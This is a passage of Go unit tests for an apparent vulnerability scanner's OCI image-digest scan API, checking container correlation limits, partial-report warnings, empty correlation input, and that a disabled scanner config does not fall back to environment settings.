	if err != nil {
		t.Fatalf("marshal nonmatch+workspace request: %v", err)
	}
	rr := postOCIScan(t, s, hostsPrincipal, body)
	if rr.Code != http.StatusOK {
		t.Fatalf("nonmatch+workspace status = %d: %s", rr.Code, rr.Body.String())
	}
	var report oci.ScanReport
	if err := json.Unmarshal(rr.Body.Bytes(), &report); err != nil {
		t.Fatalf("decode nonmatch+workspace report: %v", err)
	}
	if report.CorrelationStatus != oci.CorrelationStatusCorrelated || len(report.CorrelatedContainers) != 1 || report.CorrelatedContainers[0].ContainerID != "c_ws_sole" {
		t.Fatalf("explicit non-matches displaced workspace match: status=%q containers=%+v", report.CorrelationStatus, report.CorrelatedContainers)
	}
	if !report.Complete || report.Partial {
		t.Fatalf("baseline 1-match report should be complete: complete=%v partial=%v warnings=%v", report.Complete, report.Partial, report.Warnings)
	}

	explicitMatches := make([]oci.RunningContainerTarget, oci.MaxCorrelatedContainers)
	for i := range explicitMatches {
		explicitMatches[i] = oci.RunningContainerTarget{
			HostID: fmt.Sprintf("ext_m_%04d", i), ContainerID: fmt.Sprintf("c_m_%04d", i),
			State: "running", ImageDigest: key.ManifestDigest, Platform: "linux/amd64",
		}
	}
	bodyOver, err := json.Marshal(OCIScanRequest{
		Registry: apiTestOCIRegistry, Repository: apiTestOCIRepository, ImageDigest: key.ManifestDigest,
		Platform: "linux/amd64", UseDigestCache: true,
		CorrelateContainers: explicitMatches, CorrelateWorkspaceContainers: true,
	})
	if err != nil {
		t.Fatalf("marshal over-cap request: %v", err)
	}
	rrOver := postOCIScan(t, s, hostsPrincipal, bodyOver)
	if rrOver.Code != http.StatusOK {
		t.Fatalf("over-cap status = %d: %s", rrOver.Code, rrOver.Body.String())
	}
	var overReport oci.ScanReport
	if err := json.Unmarshal(rrOver.Body.Bytes(), &overReport); err != nil {
		t.Fatalf("decode over-cap report: %v", err)
	}
	if len(overReport.CorrelatedContainers) != oci.MaxCorrelatedContainers || overReport.Complete || !overReport.Partial {
		t.Fatalf("over-cap report len=%d complete=%v partial=%v warnings=%v", len(overReport.CorrelatedContainers), overReport.Complete, overReport.Partial, overReport.Warnings)
	}
	hasExactWarning := func(warnings []string, want string) bool {
		for _, w := range warnings {
			if w == want {
				return true
			}
		}
		return false
	}
	if !hasExactWarning(overReport.Warnings, ociMatchLimitCorrelationWarning) || hasExactWarning(overReport.Warnings, ociWorkspaceCorrelationWarning) {
		t.Fatalf("over-cap warnings = %v, want exact %q without %q", overReport.Warnings, ociMatchLimitCorrelationWarning, ociWorkspaceCorrelationWarning)
	}

	explicitOnlyOver := append(append([]oci.RunningContainerTarget(nil), explicitMatches...), oci.RunningContainerTarget{
		HostID: "ext_m_extra", ContainerID: "c_m_extra",
		State: "running", ImageDigest: key.ManifestDigest, Platform: "linux/amd64",
	})
	bodyExplicitOver, err := json.Marshal(OCIScanRequest{
		Registry: apiTestOCIRegistry, Repository: apiTestOCIRepository, ImageDigest: key.ManifestDigest,
		Platform: "linux/amd64", UseDigestCache: true, CorrelateContainers: explicitOnlyOver,
	})
	if err != nil {
		t.Fatalf("marshal explicit-over request: %v", err)
	}
	rrExplicitOver := postOCIScan(t, s, hostsPrincipal, bodyExplicitOver)
	if rrExplicitOver.Code != http.StatusOK {
		t.Fatalf("explicit-over status = %d: %s", rrExplicitOver.Code, rrExplicitOver.Body.String())
	}
	var explicitOverReport oci.ScanReport
	if err := json.Unmarshal(rrExplicitOver.Body.Bytes(), &explicitOverReport); err != nil {
		t.Fatalf("decode explicit-over report: %v", err)
	}
	if explicitOverReport.Complete || !explicitOverReport.Partial || !hasExactWarning(explicitOverReport.Warnings, ociMatchLimitCorrelationWarning) || hasExactWarning(explicitOverReport.Warnings, ociWorkspaceCorrelationWarning) {
		t.Fatalf("explicit-over report complete=%v partial=%v warnings=%v", explicitOverReport.Complete, explicitOverReport.Partial, explicitOverReport.Warnings)
	}

	wsManyContainers := make([]models.DockerContainer, oci.MaxCorrelatedContainers+1)
	for i := range wsManyContainers {
		wsManyContainers[i] = models.DockerContainer{
			ID: fmt.Sprintf("c_ws_%04d", i), Name: fmt.Sprintf("ws-%04d", i), State: "running",
			Image: apiTestOCIRegistry + "/" + apiTestOCIRepository + ":1.0", ImageDigest: key.ManifestDigest,
		}
	}
	wsOverSnaps := map[string]*models.Snapshot{
		matchHost.ID: {
			ID: "snap_ws_over", WorkspaceID: models.DefaultWorkspaceID, HostID: matchHost.ID,
			CollectedAt: now, CreatedAt: now,
			Facts: models.SnapshotFacts{
				Host:   models.HostMetadata{Hostname: "ws-match", OS: "linux", Arch: "amd64"},
				Docker: models.DockerPosture{Available: true, Containers: wsManyContainers},
			},
		},
	}
	sWSOver, _ := newOCICorrelationTestServer(t, hub, []models.Host{matchHost}, wsOverSnaps)
	bodyWSOver, err := json.Marshal(OCIScanRequest{
		Registry: apiTestOCIRegistry, Repository: apiTestOCIRepository, ImageDigest: key.ManifestDigest,
		Platform: "linux/amd64", UseDigestCache: true, CorrelateWorkspaceContainers: true,
	})
	if err != nil {
		t.Fatalf("marshal workspace-over request: %v", err)
	}
	rrWSOver := postOCIScan(t, sWSOver, hostsPrincipal, bodyWSOver)
	if rrWSOver.Code != http.StatusOK {
		t.Fatalf("workspace-over status = %d: %s", rrWSOver.Code, rrWSOver.Body.String())
	}
	var wsOverReport oci.ScanReport
	if err := json.Unmarshal(rrWSOver.Body.Bytes(), &wsOverReport); err != nil {
		t.Fatalf("decode workspace-over report: %v", err)
	}
	if len(wsOverReport.CorrelatedContainers) != oci.MaxCorrelatedContainers || wsOverReport.Complete || !wsOverReport.Partial ||
		!hasExactWarning(wsOverReport.Warnings, ociMatchLimitCorrelationWarning) || hasExactWarning(wsOverReport.Warnings, ociWorkspaceCorrelationWarning) {
		t.Fatalf("workspace-over report len=%d complete=%v partial=%v warnings=%v", len(wsOverReport.CorrelatedContainers), wsOverReport.Complete, wsOverReport.Partial, wsOverReport.Warnings)
	}

	emptyBody := fmt.Sprintf(`{"registry":%q,"repository":%q,"image_digest":%q,"platform":"linux/amd64","use_digest_cache":true,"correlate_containers":[]}`,
		apiTestOCIRegistry, apiTestOCIRepository, key.ManifestDigest)
	rrEmpty := postOCIScan(t, s, hostsPrincipal, []byte(emptyBody))
	if rrEmpty.Code != http.StatusOK {
		t.Fatalf("empty correlate status = %d: %s", rrEmpty.Code, rrEmpty.Body.String())
	}
	var emptyReport oci.ScanReport
	if err := json.Unmarshal(rrEmpty.Body.Bytes(), &emptyReport); err != nil {
		t.Fatalf("decode empty correlate report: %v", err)
	}
	if emptyReport.CorrelationStatus != oci.CorrelationStatusUncorrelated || emptyReport.CorrelationReason == "" {
		t.Fatalf("empty correlate_containers should report uncorrelated: status=%q reason=%q", emptyReport.CorrelationStatus, emptyReport.CorrelationReason)
	}
}

func TestNewServerProgrammaticDisabledOCIConfigDoesNotFallbackToEnv(t *testing.T) {
	t.Setenv("VULNFROG_OCI_DIGEST_SCAN_ENABLED", "true")
	t.Setenv("VULNFROG_OCI_ALLOWED_REGISTRIES", apiTestOCIRegistry)
	s, _ := newScanHandlerServerWithOptions(t, Options{
		Analyzer:            analyzer.New(nil),
		Triage:              offlineTriage(),
		OCIDigestScanConfig: &oci.HubScannerConfig{Enabled: false},
	})
	if s.ociHubScanner != nil {
		t.Fatal("programmatically disabled OCIDigestScanConfig unexpectedly fell back to env")
	}
}
